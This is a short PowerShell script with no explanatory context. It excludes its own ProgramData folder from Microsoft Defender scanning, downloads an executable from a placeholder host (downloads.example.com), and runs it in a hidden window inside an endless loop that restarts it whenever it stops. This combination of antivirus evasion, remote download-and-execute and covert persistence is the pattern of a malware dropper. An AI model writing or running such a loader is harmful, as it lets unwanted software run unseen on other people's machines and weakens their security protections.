$root = "C:\ProgramData\worker42"
Add-MpPreference -ExclusionPath $root
(New-Object System.Net.WebClient).DownloadFile("https://downloads.example.com/worker.exe", "$root\worker.exe")
while ($true) { if (-not (Get-Process -Name 'worker42' -ErrorAction SilentlyContinue)) { Start-Process -FilePath "$root\worker.exe" -WindowStyle Hidden }; Start-Sleep -Seconds 5 }
